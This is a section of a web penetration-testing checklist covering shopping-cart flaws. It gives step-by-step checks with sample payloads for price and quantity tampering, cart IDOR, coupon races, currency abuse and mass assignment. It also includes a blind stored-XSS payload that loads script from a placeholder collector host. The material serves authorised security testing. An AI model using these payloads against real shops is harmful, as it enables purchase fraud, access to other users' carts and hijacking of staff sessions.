<!-- status: done -->
## WEB-FXN-13 · Cart / add-to-cart {#web-fxn-13}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-LOG-01](#web-log-01) · **🔧 Payload bank** [→41](#web-hunt-41) · **Checks** 11 (4×P1, 5×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Feature · shopping cart — comprehensive, step-by-step. Benign proof only, on your own cart/account; stop before completing a real payment. Tooling: Burp (Proxy/Repeater/Turbo Intruder).

### Checks (priority order)

#### 🔴 **P1** Price / amount tampering
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** add-to-cart or cart-update sends a price/amount the server trusts.

1. Capture the add-to-cart request; identify every money field (price, amount, unit_price, currency, total).
2. In Repeater, lower the price to near-zero and resend; re-read the cart to see the server-side quoted total.
3. Stop at the quote — do not proceed to payment.

~~~~text
PAYLOAD: {"item":123,"price":0.01} · amount=1
~~~~

**Confirm:** the server accepts the tampered price pre-payment.  
**Escalate:** buy for near-zero → financial loss.

#### 🔴 **P1** Negative / overflow quantity
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** quantity is client-controlled.

1. Set qty negative and re-read the total — does it credit you?
2. Try a huge value (integer overflow) and a fractional value.
3. Check the computed total server-side, not just the UI.

~~~~text
PAYLOAD: qty=-5 · qty=99999999999 · qty=0.0001
~~~~

**Confirm:** a negative/overflow qty credits you or breaks the total.  
**Escalate:** self-credit / financial.

#### 🔴 **P1** Cart IDOR (read/modify others' cart)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** cart requests carry a cart/user id.

1. With two accounts, capture A's cart read/update; swap the cart_id/user_id to B.
2. Read B's cart, then make one benign change to prove write.

~~~~text
PAYLOAD: GET /cart?id=<B> · POST /cart/add {"cart_id":<B>,...}
~~~~

**Confirm:** you read/change another user's cart.  
**Escalate:** cross-user data / manipulation.

#### 🟠 **P2** Add out-of-stock / restricted / hidden item
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** stock or eligibility is enforced only in the UI.

1. Add an out-of-stock / region-locked / not-yet-released SKU directly by id.
2. Try admin/internal/sample SKUs the UI hides (guess or harvest ids from JS/API).

~~~~text
PAYLOAD: POST /cart/add {"sku":"HIDDEN-001","qty":1}
~~~~

**Confirm:** a restricted item enters the cart.  
**Escalate:** logic bypass / early access.

#### 🟠 **P2** Coupon reuse / stacking / race in cart
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a discount code applies in the cart.

1. Apply a single-use coupon, then replay the apply request to test reuse.
2. Try stacking several codes; then fire the redeem in parallel (Turbo Intruder) to beat the counter.

~~~~text
PAYLOAD: replay POST /cart/coupon {"code":"SAVE50"} · 30× parallel
~~~~

**Confirm:** a one-time code applies more than once.  
**Escalate:** unlimited discount / financial.

#### 🟠 **P2** Currency / rounding abuse
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the cart supports multiple currencies.

1. Switch currency so a USD figure is read as a cheaper unit; check the real charged total.
2. Exploit rounding on a sub-cent price across many units.

~~~~text
PAYLOAD: currency=IDR with a USD amount · price=1.004 × N
~~~~

**Confirm:** currency/rounding lowers the real total.  
**Escalate:** financial.

#### 🟠 **P2** Mass-assignment on cart item
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the cart item binds the request body.

1. On a cart line, inject fields the UI never sends.
2. Re-read the cart to confirm the injected attribute persisted.

~~~~text
PAYLOAD: {"sku":1,"qty":1,"discount":100,"tax_exempt":true,"price":0}
~~~~

**Confirm:** an injected line attribute sticks.  
**Escalate:** financial / logic.

#### 🟡 **P3** Stored XSS via cart notes / gift message
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the cart carries a free-text note rendered later to staff/fulfillment.

1. Put a blind-XSS marker in gift-message / order-note / custom-engraving fields.
2. Use a self-hosted collector and wait for an admin/fulfillment render.

~~~~text
PAYLOAD: gift_note = '"><script src=//YOUR-COLLECTOR/x.js></script>
~~~~

**Confirm:** the collector fires in a staff context.  
**Escalate:** admin XSS.

#### 🟠 **P2** Race: cart → checkout stock / limit
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a per-user or stock limit exists.

1. Add up to the limit, then fire parallel add/checkout requests to exceed stock or a one-per-user cap.
2. Confirm the over-limit state afterwards.

~~~~text
PAYLOAD: parallel add/checkout ×30 on a limited item
~~~~

**Confirm:** you exceed stock / the per-user cap.  
**Escalate:** over-sell / limit bypass.

#### Named exploit chains (disclosed reports)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. Real chains from disclosed HackerOne reports. Observe/recon freely; green-light before any state-changing exploit step, prove benignly, then stop.

#### 🔴 **P1** Price / quantity / amount tampering (negative, zero, currency) · H1 #1089978 (Shopify PoS) · #2552027 (Shopify free checkout)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the cart trusts client-sent price/qty/amount.

1. Intercept add-to-cart / update; set a negative or zero quantity/price, or a cheaper currency.
2. Proceed toward checkout and watch the order total.

~~~~text
PAYLOAD: updates[PRODUCTID]=-1 · price=0 · amount=-100
~~~~

**Confirm:** the total reflects the tampered value. Stop before completing payment.  
**Impact:** free/negative goods, overcharge/chargeback abuse.
